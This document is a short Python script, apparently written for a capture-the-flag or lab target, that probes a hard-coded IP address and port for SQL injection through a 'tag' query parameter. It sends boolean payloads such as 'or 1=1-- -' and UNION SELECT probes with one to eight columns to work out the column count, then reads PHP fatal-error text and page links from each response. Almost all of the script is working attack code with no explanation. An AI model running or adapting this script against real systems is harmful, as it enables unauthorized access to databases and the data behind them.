# -*- coding: utf-8 -*-
import re, requests, urllib3
urllib3.disable_warnings()
BASE = "http://110.42.47.164:32092"
S = requests.Session()
S.headers.update({"User-Agent": "Mozilla/5.0"})


def inj(tag):
    r = S.get(BASE + "/", params={"tag": tag}, timeout=25)
    b = r.text
    if "Fatal error" in b:
        m = re.search(r"Uncaught (\w+): (.*?) in /app", b, re.S)
        return "ERR", (" ".join(m.group(0).split())[:220] if m else " ".join(b.split())[:220]), b
    links = re.findall(r'<a href="/\?p=(\d+)">(.*?)</a>', b, re.S)
    return "OK", "len=%d n=%d %s" % (len(b), len(links), [(" ".join(t.split())[:40]) for _, t in links][:10]), b


print("=== sanity/confirmation of raw-SQL context")
for t in ["or 1=1-- -", "or 1=2-- -", "or 1=1 union select 1-- -",
          "or 1=1 union select 1,2-- -", "or 1=1 union select 1,2,3-- -",
          "or 1=1 union select 1,2,3,4-- -", "or 1=1 union select 1,2,3,4,5-- -",
          "or 1=1 union select 1,2,3,4,5,6-- -", "or 1=1 union select 1,2,3,4,5,6,7-- -",
          "or 1=1 union select 1,2,3,4,5,6,7,8-- -"]:
    st, info, _ = inj(t)
    print("%-46r %-4s %s" % (t, st, info))
